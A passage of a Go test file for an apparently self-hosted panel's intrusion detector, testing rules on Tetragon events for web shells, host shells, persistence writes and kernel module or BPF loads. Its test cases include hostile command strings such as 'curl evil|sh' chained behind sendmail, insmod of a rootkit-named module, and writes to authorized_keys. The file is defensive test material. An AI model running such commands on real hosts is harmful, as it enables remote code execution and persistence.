package guard

import (
	"context"
	"errors"
	"fmt"
	"os"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/cilium/tetragon/api/v1/tetragon"
	"google.golang.org/protobuf/types/known/timestamppb"
	"google.golang.org/protobuf/types/known/wrapperspb"

	"github.com/ingrest-dev/ingrest/internal/containers"
	"github.com/ingrest-dev/ingrest/internal/edge"
	"github.com/ingrest-dev/ingrest/internal/fielderr"
)

const panelBin = "/opt/ingrest/bin/ingrest"

func testJudge() judge {
	return judge{panel: panelBin, skipCtr: func(id string) bool { return id == "buildkit0001" }, edgeCtr: func(id string) bool { return id == "edge0001" }, inTree: func(m string) bool { return m == "nfsd" || m == "br_netfilter" }}
}

func TestKernelModulesList(t *testing.T) {
	dir := t.TempDir()
	write := func(file, body string, at time.Time) {
		t.Helper()
		if err := os.WriteFile(dir+"/"+file, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chtimes(dir+"/"+file, at, at); err != nil {
			t.Fatal(err)
		}
	}
	now := time.Now()
	write("modules.order", "kernel/fs/lockd/lockd.ko\nkernel/fs/nfsd/nfsd.ko\nkernel/net/bridge/bridge.ko\nkernel/net/bridge/br_netfilter.ko\nkernel/drivers/hwmon/nct6775-core.ko\n", now)
	write("modules.dep", "kernel/fs/nfsd/nfsd.ko: kernel/fs/lockd/lockd.ko\nkernel/net/bridge/br_netfilter.ko.xz: kernel/net/bridge/bridge.ko.xz\nkernel/drivers/hwmon/nct6775-core.ko.zst:\nupdates/dkms/zfs.ko: updates/dkms/spl.ko\nkernel/extra/evil.ko:\n", now)
	m := &moduleIndex{dir: dir}
	for name, want := range map[string]bool{"nfsd": true, "br_netfilter": true, "nct6775_core": true, "nct6775-core": true, "zfs": false, "evil": false, "lockd": false} {
		if m.inTree(name) != want {
			t.Fatalf("%s: want %v", name, want)
		}
	}
	write("modules.dep", "updates/br_netfilter.ko: kernel/net/bridge/bridge.ko.xz\nkernel/fs/nfsd/nfsd.ko:\n", now.Add(time.Minute))
	if m.inTree("br_netfilter") || !m.inTree("nfsd") {
		t.Fatal("a module overridden in updates/ after depmod must not count as in-tree")
	}
	if err := os.Remove(dir + "/modules.order"); err != nil {
		t.Fatal(err)
	}
	if m.inTree("nfsd") {
		t.Fatal("a missing modules.order must trust nothing")
	}
	if (&moduleIndex{dir: dir + "/missing"}).inTree("nfsd") {
		t.Fatal("a missing index must trust nothing")
	}
}

func TestRules(t *testing.T) {
	j := testJudge()
	web := proc{Binary: "/usr/sbin/php-fpm8.3", Container: "abc123"}
	started := time.Date(2026, 11, 23, 12, 0, 0, 0, time.UTC)
	late, early := started.Add(10*time.Minute), started.Add(20*time.Second)
	withAnc := func(ev event, anc ...string) event {
		for _, a := range anc {
			ctr, bin, ok := strings.Cut(a, ":")
			if !ok {
				ctr, bin = "", a
			}
			ev.Ancestors, ev.AncCtrs = append(ev.Ancestors, bin), append(ev.AncCtrs, ctr)
		}
		return ev
	}
	hostParent := func(ev event) event {
		ev.Parent.Container = ""
		return ev
	}
	app := func(child, parent string, at time.Time) event {
		return event{Kind: "exec", At: at, InitStart: started, Proc: proc{Binary: child, Container: "abc123"}, Parent: proc{Binary: parent, Container: "abc123"}}
	}
	host := func(child, parent string, anc ...string) event {
		return event{Kind: "exec", Proc: proc{Binary: child}, Parent: proc{Binary: parent}, Ancestors: append(anc, "/usr/lib/systemd/systemd")}
	}
	for _, tc := range []struct {
		name string
		ev   event
		rule string
	}{
		{"shell from php-fpm", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c id", Container: "abc123"}, Parent: web}, RuleWebShell},
		{"curl from nginx", event{Kind: "exec", Proc: proc{Binary: "/usr/bin/curl", Args: "http://x"}, Parent: proc{Binary: "/usr/local/nginx/sbin/nginx"}}, RuleWebShell},
		{"any program from nginx in the edge", event{Kind: "exec", Proc: proc{Binary: "/tmp/x", Container: "edge0001"}, Parent: proc{Binary: edge.NginxBinary, Container: "edge0001"}}, RuleEdgeExec},
		{"shell from nginx in the edge stays a web shell", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Container: "edge0001"}, Parent: proc{Binary: edge.NginxBinary, Container: "edge0001"}}, RuleWebShell},
		{"nginx named binary elsewhere in the edge", event{Kind: "exec", Proc: proc{Binary: "/tmp/nginx", Container: "edge0001"}, Parent: proc{Binary: edge.NginxBinary, Container: "edge0001"}}, RuleEdgeExec},
		{"nginx starts nginx in the edge", event{Kind: "exec", Proc: proc{Binary: edge.NginxBinary, Container: "edge0001"}, Parent: proc{Binary: edge.NginxBinary, Container: "edge0001"}}, ""},
		{"program from nginx in another container", event{Kind: "exec", Proc: proc{Binary: "/tmp/x", Container: "abc123"}, Parent: proc{Binary: "/usr/sbin/nginx", Container: "abc123"}}, ""},
		{"program from a shell in the edge", event{Kind: "exec", Proc: proc{Binary: "/tmp/x", Container: "edge0001"}, Parent: proc{Binary: "/bin/sh", Container: "edge0001"}}, ""},
		{"python from apache2", event{Kind: "exec", Proc: proc{Binary: "/usr/bin/python3.12"}, Parent: proc{Binary: "/usr/sbin/apache2"}}, RuleWebShell},
		{"mail() through sh", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: `-c "/usr/sbin/sendmail -t -i"`}, Parent: web}, ""},
		{"convert from php-fpm", event{Kind: "exec", Proc: proc{Binary: "/usr/bin/convert"}, Parent: web}, ""},
		{"shell from sshd", event{Kind: "exec", Proc: proc{Binary: "/bin/bash"}, Parent: proc{Binary: "/usr/sbin/sshd"}}, ""},
		{"php written by php-fpm", event{Kind: "write", Proc: web, Path: "/var/www/html/wp-content/uploads/x.php"}, RuleCodeWrite},
		{"php written by the panel", event{Kind: "write", Proc: proc{Binary: panelBin}, Path: "/srv/sites/a/index.php"}, ""},
		{"php written by git under the panel", event{Kind: "write", Proc: proc{Binary: "/usr/bin/git"}, Parent: proc{Binary: "/usr/bin/git"}, Ancestors: []string{"/usr/bin/git", panelBin}, Path: "/srv/apps/a/releases/1/index.php"}, ""},
		{"php in buildkit", event{Kind: "write", Proc: proc{Binary: "/usr/bin/composer", Container: "buildkit0001"}, Path: "/app/vendor/a.php"}, ""},
		{"php from dpkg", event{Kind: "write", Proc: proc{Binary: "/usr/bin/dpkg"}, Path: "/usr/share/php/a.php"}, ""},
		{"cron by a stranger", event{Kind: "write", Proc: proc{Binary: "/usr/bin/bash"}, Parent: proc{Binary: "/usr/sbin/php-fpm8.3"}, Path: "/etc/cron.d/x"}, RulePersistence},
		{"authorized_keys on the host", event{Kind: "write", Proc: proc{Binary: "/usr/bin/tee"}, Path: "/home/deploy/.ssh/authorized_keys"}, RulePersistence},
		{"authorized_keys in a container", event{Kind: "write", Proc: proc{Binary: "/usr/bin/tee", Container: "abc123"}, Path: "/root/.ssh/authorized_keys"}, ""},
		{"passwd in a container", event{Kind: "write", Proc: proc{Binary: "/usr/sbin/adduser", Container: "abc123"}, Path: "/etc/passwd"}, ""},
		{"passwd by useradd", event{Kind: "write", Proc: proc{Binary: "/usr/sbin/useradd"}, Path: "/etc/passwd"}, ""},
		{"passwd in a BuildKit RUN step", event{Kind: "write", Proc: proc{Binary: "/usr/sbin/adduser", Args: "-D -H -u 10001 pb"}, Parent: proc{Binary: "/bin/sh"}, Ancestors: []string{"/usr/bin/buildkit-runc", "/usr/bin/buildkitd", "/usr/bin/buildkitd-entrypoint", "/usr/bin/containerd-shim-runc-v2", "/usr/bin/containerd", "/usr/lib/systemd/systemd"}, Path: "/etc/passwd+"}, ""},
		{"shell started by BuildKit runc", event{Kind: "write", Proc: proc{Binary: "/usr/bin/tee"}, Parent: proc{Binary: "/usr/bin/buildkit-runc"}, Ancestors: []string{"/usr/bin/buildkitd"}, Path: "/etc/cron.d/x"}, ""},
		{"buildkit-runc outside a system dir", event{Kind: "write", Proc: proc{Binary: "/usr/sbin/adduser"}, Parent: proc{Binary: "/bin/sh"}, Ancestors: []string{"/tmp/buildkit-runc", "/usr/bin/buildkitd"}, Path: "/etc/passwd+"}, RulePersistence},
		{"buildkitd without its runc", event{Kind: "write", Proc: proc{Binary: "/usr/bin/tee"}, Parent: proc{Binary: "/bin/sh"}, Ancestors: []string{"/usr/bin/buildkitd"}, Path: "/etc/cron.d/x"}, RulePersistence},
		{"RUN step shell under BuildKit runc", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c npm ci"}, Parent: proc{Binary: "/usr/bin/buildkit-runc"}, Ancestors: []string{"/usr/bin/buildkitd", "/usr/bin/buildkitd-entrypoint", "/usr/lib/systemd/systemd"}}, ""},
		{"shell from buildkit-runc outside a system dir", event{Kind: "exec", Proc: proc{Binary: "/bin/sh"}, Parent: proc{Binary: "/tmp/buildkit-runc"}, Ancestors: []string{"/usr/bin/buildkitd", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"shell from buildkit-runc without buildkitd", event{Kind: "exec", Proc: proc{Binary: "/bin/sh"}, Parent: proc{Binary: "/usr/bin/buildkit-runc"}, Ancestors: []string{"/usr/local/bin/agent", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"shell from a buildkit-runc named binary in an app container", event{Kind: "exec", At: late, InitStart: started, Proc: proc{Binary: "/bin/sh", Container: "abc123"}, Parent: proc{Binary: "/usr/bin/buildkit-runc", Container: "abc123"}, Ancestors: []string{"/usr/bin/buildkitd"}}, RuleAppShell},
		{"interactive shell from node in a BuildKit RUN step stays visible", event{Kind: "exec", Proc: proc{Binary: "/usr/bin/bash", Args: "-i"}, Parent: proc{Binary: "/usr/local/bin/node"}, Ancestors: []string{"/bin/sh", "/usr/bin/buildkit-runc", "/usr/bin/buildkitd", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"host shell writes passwd", event{Kind: "write", Proc: proc{Binary: "/usr/sbin/adduser"}, Parent: proc{Binary: "/bin/sh"}, Ancestors: []string{"/usr/sbin/sshd", "/usr/lib/systemd/systemd"}, Path: "/etc/passwd+"}, RulePersistence},
		{"systemd unit by apt", event{Kind: "write", Proc: proc{Binary: "/usr/bin/cp"}, Ancestors: []string{"/usr/bin/dpkg", "/usr/bin/apt-get"}, Path: "/etc/systemd/system/x.service"}, ""},
		{"unit by unattended-upgrade", event{Kind: "write", Proc: proc{Binary: "/usr/bin/python3.13", Args: "/usr/bin/unattended-upgrade"}, Path: "/etc/systemd/system/x.service"}, ""},
		{"cron by the panel", event{Kind: "write", Proc: proc{Binary: panelBin}, Path: "/etc/cron.d/ingrest"}, ""},
		{"plain file", event{Kind: "write", Proc: web, Path: "/var/www/html/uploads/a.jpg"}, ""},
		{"node app runs sh", app("/bin/sh", "/usr/local/bin/node", late), RuleAppShell},
		{"gunicorn runs curl", app("/usr/bin/curl", "/usr/local/bin/gunicorn", late), RuleAppShell},
		{"java runs bash", app("/bin/bash", "/opt/java/openjdk/bin/java", late), RuleAppShell},
		{"entrypoint script right after start", app("/bin/sh", "/usr/local/bin/node", early), ""},
		{"shell script runs curl", app("/usr/bin/curl", "/bin/sh", late), ""},
		{"busybox ash runs wget", app("/bin/busybox", "/bin/busybox", late), ""},
		{"node cluster forks node", app("/usr/local/bin/node", "/usr/local/bin/node", late), ""},
		{"pid 1 shell from the shim", hostParent(app("/bin/sh", "/usr/bin/containerd-shim-runc-v2", late)), ""},
		{"shell from a shim named binary inside the container", app("/bin/sh", "/usr/bin/containerd-shim-runc-v2", late), RuleAppShell},
		{"tini under a shim named binary inside the container", withAnc(app("/bin/sh", "/sbin/tini", late), "abc123:/usr/bin/containerd-shim-runc-v2"), RuleAppShell},
		{"tini with no ancestors in the event", app("/bin/sh", "/sbin/tini", late), RuleAppShell},
		{"tini with no ancestors inside the start grace", app("/bin/sh", "/sbin/tini", early), ""},
		{"docker --init shell as Tetragon reports it", withAnc(app("/bin/sh", "/sbin/docker-init", late), "/usr/bin/containerd-shim-runc-v2", "/usr/bin/containerd-shim-runc-v2", "/usr/bin/containerd"), ""},
		{"shell from runc exec as Tetragon reports it", hostParent(app("/bin/sh", "/usr/bin/runc", late)), ""},
		{"tini as pid 1 starts a shell", withAnc(app("/bin/sh", "/tini", late), "/usr/bin/containerd-shim-runc-v2"), ""},
		{"dumb-init as pid 1 starts a shell", withAnc(app("/bin/sh", "/usr/local/bin/dumb-init", late), "/usr/bin/containerd-shim-runc-v2"), ""},
		{"tini started by the app", withAnc(app("/bin/sh", "/sbin/tini", late), "/usr/local/bin/node", "/usr/bin/containerd-shim-runc-v2"), RuleAppShell},
		{"tini under a fake shim", withAnc(app("/bin/sh", "/sbin/tini", late), "/tmp/containerd-shim-runc-v2"), RuleAppShell},
		{"shell from a fake runc in a container", app("/bin/sh", "/tmp/runc", late), RuleAppShell},
		{"shell from host runc", hostParent(app("/bin/sh", "/usr/sbin/runc", late)), ""},
		{"shell from a runc written into the container", app("/bin/sh", "/usr/sbin/runc", late), RuleAppShell},
		{"host shell from a fake runc", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-i"}, Parent: proc{Binary: "/tmp/runc"}, Ancestors: []string{"/usr/local/bin/agent", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"host shell from a fake shim in /dev/shm", event{Kind: "exec", Proc: proc{Binary: "/bin/sh"}, Parent: proc{Binary: "/dev/shm/containerd-shim-x"}, Ancestors: []string{"/usr/local/bin/agent", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"host shell from the real shim", event{Kind: "exec", Proc: proc{Binary: "/bin/sh"}, Parent: proc{Binary: "/usr/bin/containerd-shim-runc-v2"}, Ancestors: []string{"/usr/bin/containerd", "/usr/lib/systemd/systemd"}}, ""},
		{"app runs convert", app("/usr/bin/convert", "/usr/local/bin/node", late), ""},
		{"app sends mail through sh", event{Kind: "exec", At: late, InitStart: started, Proc: proc{Binary: "/bin/sh", Args: "-c sendmail -t", Container: "abc123"}, Parent: proc{Binary: "/usr/local/bin/node"}}, ""},
		{"php-fpm in a container stays web_shell", app("/bin/sh", "/usr/sbin/php-fpm8.3", late), RuleWebShell},
		{"app shell in a system container", event{Kind: "exec", At: late, InitStart: started, Proc: proc{Binary: "/bin/sh", Container: "buildkit0001"}, Parent: proc{Binary: "/usr/bin/buildkitd"}}, ""},
		{"postgres runs sh", host("/bin/sh", "/usr/lib/postgresql/17/bin/postgres"), RuleHostShell},
		{"redis runs curl", host("/usr/bin/curl", "/usr/bin/redis-server"), RuleHostShell},
		{"python service runs bash", host("/bin/bash", "/usr/bin/python3.13"), RuleHostShell},
		{"python under an ssh session", host("/bin/sh", "/usr/bin/python3.13", "/bin/bash", "/usr/lib/openssh/sshd-session", "/usr/sbin/sshd"), ""},
		{"login shell from sshd", host("/bin/bash", "/usr/lib/openssh/sshd-session", "/usr/sbin/sshd"), ""},
		{"cron job", host("/bin/sh", "/usr/sbin/cron"), ""},
		{"logrotate postrotate script", host("/bin/sh", "/usr/sbin/logrotate"), ""},
		{"service under a logrotate script runs sh", host("/bin/sh", "/usr/bin/python3.13", "/bin/sh", "/usr/sbin/logrotate"), RuleHostShell},
		{"shell from a fake logrotate", host("/bin/sh", "/tmp/logrotate"), RuleHostShell},
		{"logrotate run by a service user", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", UID: 33}, Parent: proc{Binary: "/usr/sbin/logrotate", UID: 33}, Ancestors: []string{"/usr/sbin/php-fpm8.3", "/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"logrotate of a user systemd instance", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", UID: 1000}, Parent: proc{Binary: "/usr/sbin/logrotate", UID: 1000}, Ancestors: []string{"/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"root logrotate started by a service", host("/bin/sh", "/usr/sbin/logrotate", "/usr/bin/python3.13"), RuleHostShell},
		{"logrotate unit through systemd-executor", host("/bin/sh", "/usr/sbin/logrotate", "/proc/self/fd/3"), ""},
		{"logrotate under an fexecve'd program of a service", host("/bin/sh", "/usr/sbin/logrotate", "/proc/self/fd/3", "/usr/bin/python3.13"), RuleHostShell},
		{"systemd unit script", host("/bin/sh", "/usr/lib/systemd/systemd"), ""},
		{"apt hook", host("/bin/sh", "/usr/bin/perl", "/usr/bin/dpkg", "/usr/bin/apt-get"), ""},
		{"panel terminal", host("/bin/bash", "/usr/bin/runuser", panelBin), ""},
		{"host shell runs curl", host("/usr/bin/curl", "/bin/bash"), ""},
		{"host service runs python", host("/usr/bin/python3", "/usr/sbin/rsyslogd"), ""},
		{"kernel thread runs sh", host("/bin/sh", "[kworker/0:1]"), ""},
		{"docker exec node runs sh", event{Kind: "exec", At: late, InitStart: started, Proc: proc{Binary: "/bin/sh", Container: "abc123", Outside: true}, Parent: proc{Binary: "/usr/local/bin/node", Container: "abc123", Outside: true}}, ""},
		{"python app runs uname", app("/usr/bin/uname", "/usr/local/bin/python3.13", late), ""},
		{"host shell with an interactive name in args", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c curl x/sudo | sh"}, Parent: proc{Binary: "/usr/lib/postgresql/17/bin/postgres"}, Ancestors: []string{"/usr/lib/systemd/systemd"}}, RuleHostShell},
		{"host shell under a fake cron", host("/bin/sh", "/usr/lib/postgresql/17/bin/postgres", "/tmp/cron"), RuleHostShell},
		{"insmod from a root shell", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod"}, Parent: proc{Binary: "/bin/bash"}, Path: "module diamorphine"}, RuleKernelLoad},
		{"modprobe from a root shell", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/bin/bash"}, Ancestors: []string{"/bin/bash", "/usr/sbin/sshd", "/usr/lib/systemd/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"modprobe asked by the kernel", event{Kind: "kernel", Proc: proc{Binary: "/sbin/modprobe"}, Parent: proc{Binary: "[kworker/u8:3-flush-8:0]"}, Ancestors: []string{"[kthreadd]"}, Path: "module vxlan"}, ""},
		{"modprobe with no parent", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Path: "module nf_tables"}, ""},
		{"insmod under a kernel thread name", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod"}, Parent: proc{Binary: "[kworker/0:1]"}, Path: "module evil"}, RuleKernelLoad},
		{"modprobe from udev", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/kmod"}, Parent: proc{Binary: "/usr/lib/systemd/systemd-udevd"}, Path: "module e1000"}, ""},
		{"modprobe run as a unit by systemd-run", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "evil"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"in-tree module from a unit's modprobe", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "-abq nfsd"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, ""},
		{"in-tree module from a unit run by systemd-executor", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/proc/self/fd/16"}, Ancestors: []string{"/usr/lib/systemd/systemd"}, Path: "module nfsd"}, ""},
		{"in-tree name from an fexecve'd shell child", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/proc/self/fd/3"}, Ancestors: []string{"/bin/bash", "/usr/lib/systemd/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"out-of-tree module from a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/proc/self/fd/16"}, Ancestors: []string{"/usr/lib/systemd/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"in-tree module from a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/proc/self/fd/16"}, Ancestors: []string{"/usr/lib/systemd/systemd"}, Path: "module br_netfilter"}, ""},
		{"in-tree module from a root shell", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/bin/bash"}, Path: "module br_netfilter"}, RuleKernelLoad},
		{"in-tree module from a shell's modprobe", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/bin/bash"}, Path: "module nfsd"}, RuleKernelLoad},
		{"in-tree name from a fake systemd", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/tmp/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"shell hides behind a sendmail word", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c 'curl evil|sh; : sendmail'"}, Parent: web}, RuleWebShell},
		{"msmtp through sh", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c msmtp -t"}, Parent: web}, ""},
		{"shell chains a command after sendmail", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: `-c "sendmail -t; curl evil|sh"`}, Parent: web}, RuleWebShell},
		{"interpreter runs a script named sendmail", event{Kind: "exec", Proc: proc{Binary: "/usr/bin/perl", Args: "sendmail"}, Parent: web}, RuleWebShell},
		{"shell runs a sendmail from tmp", event{Kind: "exec", Proc: proc{Binary: "/bin/sh", Args: "-c /tmp/x/sendmail -t"}, Parent: web}, RuleWebShell},
		{"host shell under a fake init", host("/bin/sh", "/tmp/init"), RuleHostShell},
		{"modules at boot", event{Kind: "kernel", Proc: proc{Binary: "/usr/lib/systemd/systemd-modules-load"}, Path: "module wireguard"}, ""},
		{"module from a dkms build", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/bin/sh"}, Ancestors: []string{"/bin/sh", "/usr/bin/dpkg", "/usr/bin/apt-get"}, Path: "module zfs"}, ""},
		{"module loaded by the panel", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: panelBin}, Path: "module br_netfilter"}, ""},
		{"insmod of a module under an apt-like path", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod", Args: "/tmp/apt/evil.ko"}, Parent: proc{Binary: "/bin/bash"}, Path: "module evil"}, RuleKernelLoad},
		{"insmod under a fake dpkg", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod"}, Parent: proc{Binary: "/tmp/dpkg"}, Path: "module evil"}, RuleKernelLoad},
		{"module from a shell in the panel terminal", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod"}, Parent: proc{Binary: "/bin/bash"}, Ancestors: []string{panelBin, "/usr/lib/systemd/systemd"}, Path: "module evil"}, RuleKernelLoad},
		{"module from a fake modules-load", event{Kind: "kernel", Proc: proc{Binary: "/tmp/systemd-modules-load"}, Parent: proc{Binary: "/bin/bash"}, Path: "module evil"}, RuleKernelLoad},
		{"bpf from a fake runc", event{Kind: "kernel", Proc: proc{Binary: "/tmp/runc"}, Parent: proc{Binary: "/bin/bash"}, Path: "bpf KPROBE"}, RuleKernelLoad},
		{"modprobe under a fake udevd", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe"}, Parent: proc{Binary: "/dev/shm/systemd-udevd"}, Path: "module evil"}, RuleKernelLoad},
		{"bpf from runc", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/runc"}, Parent: proc{Binary: "/usr/bin/containerd-shim-runc-v2"}, Path: "bpf CGROUP_DEVICE"}, ""},
		{"bpf from buildkit runc", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/buildkit-runc"}, Parent: proc{Binary: "/usr/bin/buildkitd"}, Ancestors: []string{"/usr/bin/buildkitd-entrypoint", "/usr/bin/containerd-shim-runc-v2"}, Path: "bpf CGROUP_DEVICE"}, ""},
		{"bpf kprobe from buildkit runc", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/buildkit-runc"}, Parent: proc{Binary: "/usr/bin/buildkitd"}, Path: "bpf KPROBE"}, RuleKernelLoad},
		{"bpf from buildkit runc under a shell", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/buildkit-runc"}, Parent: proc{Binary: "/bin/sh"}, Path: "bpf CGROUP_DEVICE"}, RuleKernelLoad},
		{"bpf from systemd", event{Kind: "kernel", Proc: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "bpf CGROUP_SKB sd_fw_ingress"}, ""},
		{"bpf from a dockerd copy nested in /usr/lib", event{Kind: "kernel", Proc: proc{Binary: "/usr/lib/x/dockerd"}, Path: "bpf KPROBE"}, RuleKernelLoad},
		{"host shell under a nested fake sshd", host("/bin/sh", "/usr/lib/postgresql/17/bin/postgres", "/usr/lib/x/sshd"), RuleHostShell},
		{"bpf from a shell child under systemd", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/bpftool"}, Parent: proc{Binary: "/bin/bash"}, Ancestors: []string{"/bin/bash", "/usr/lib/systemd/systemd"}, Path: "bpf XDP"}, RuleKernelLoad},
		{"bpf from a privileged container", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/agent", Container: "abc123"}, Parent: proc{Binary: "/usr/bin/containerd-shim-runc-v2"}, Path: "bpf KPROBE"}, RuleKernelLoad},
		{"bpf from tetragon itself", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/tetragon", Container: "buildkit0001"}, Path: "bpf KPROBE"}, ""},
		{"insmod of a file named like an in-tree module from a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/kmod", Args: "/tmp/nfsd.ko"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, RuleKernelLoad},
		{"kmod insmod by relative name from a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/kmod", Args: "insmod nfsd"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, RuleKernelLoad},
		{"modprobe from another module root by a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "-d /tmp/root nfsd"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, RuleKernelLoad},
		{"modprobe of another kernel version by a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "-qS 6.1.0-evil nfsd"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, RuleKernelLoad},
		{"modprobe with a config of its own by a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "--config=evil.conf nfsd"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, RuleKernelLoad},
		{"in-tree module with parameters from a unit", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "-q nfsd nfs4_disable_idmapping=1"}, Parent: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "module nfsd"}, ""},
		{"panel cron command runs insmod", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/insmod", Args: "/tmp/evil.ko"}, Parent: proc{Binary: panelBin}, Path: "module evil"}, RuleKernelLoad},
		{"panel runs modprobe from another root", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/modprobe", Args: "-d /tmp/root wireguard"}, Parent: proc{Binary: panelBin}, Path: "module wireguard"}, RuleKernelLoad},
		{"bpf from a panel child", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/bpftool", Args: "prog load evil.o /sys/fs/bpf/x"}, Parent: proc{Binary: panelBin}, Path: "bpf KPROBE"}, RuleKernelLoad},
		{"panel child insmod of a relative out-of-tree file", event{Kind: "kernel", Proc: proc{Binary: "/usr/bin/kmod", Args: "evil"}, Parent: proc{Binary: panelBin}, Path: "module evil"}, RuleKernelLoad},
		{"bpf loaded by the panel itself", event{Kind: "kernel", Proc: proc{Binary: panelBin}, Path: "bpf CGROUP_SKB"}, ""},
		{"kexec from a panel child", event{Kind: "kernel", Proc: proc{Binary: "/usr/sbin/kexec"}, Parent: proc{Binary: panelBin}, Path: "kexec"}, RuleKernelLoad},
		{"kexec even from systemd", event{Kind: "kernel", Proc: proc{Binary: "/usr/lib/systemd/systemd"}, Path: "kexec"}, RuleKernelLoad},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h, ok := j.eval(tc.ev)
			if got := map[bool]string{true: h.Rule, false: ""}[ok]; got != tc.rule {
				t.Fatalf("rule %q, want %q", got, tc.rule)
			}
			if ok && h.Severity != severities[tc.rule] {
				t.Fatalf("severity %q", h.Severity)
			}
		})
	}
}

func TestFromProto(t *testing.T) {
	now := time.Now()
	exec := &tetragon.GetEventsResponse{Time: timestamppb.New(now), Event: &tetragon.GetEventsResponse_ProcessExec{ProcessExec: &tetragon.ProcessExec{
		Process:   &tetragon.Process{Binary: "/bin/sh", Arguments: "-c id", Docker: "67437fecb8276ff34874bd037b4ba6b", ProcessCredentials: &tetragon.ProcessCredentials{Uid: wrapperspb.UInt32(33)}},
		Parent:    &tetragon.Process{Binary: "/usr/sbin/php-fpm8.3"},
		Ancestors: []*tetragon.Process{{Binary: "/usr/bin/containerd-shim-runc-v2"}},
	}}}
	ev, ok := fromProto(exec)
	if !ok || ev.Kind != "exec" || ev.Proc.Container != "67437fecb8276ff34874bd037b4ba6b" || ev.Proc.UID != 33 || ev.Parent.Binary != "/usr/sbin/php-fpm8.3" || !slices.Equal(ev.Ancestors, []string{"/usr/bin/containerd-shim-runc-v2"}) {
		t.Fatalf("exec %+v", ev)
	}
	write := &tetragon.GetEventsResponse{Event: &tetragon.GetEventsResponse_ProcessKprobe{ProcessKprobe: &tetragon.ProcessKprobe{
		FunctionName: "security_file_permission",
		Process:      &tetragon.Process{Binary: "/bin/sh", Uid: wrapperspb.UInt32(1000)},
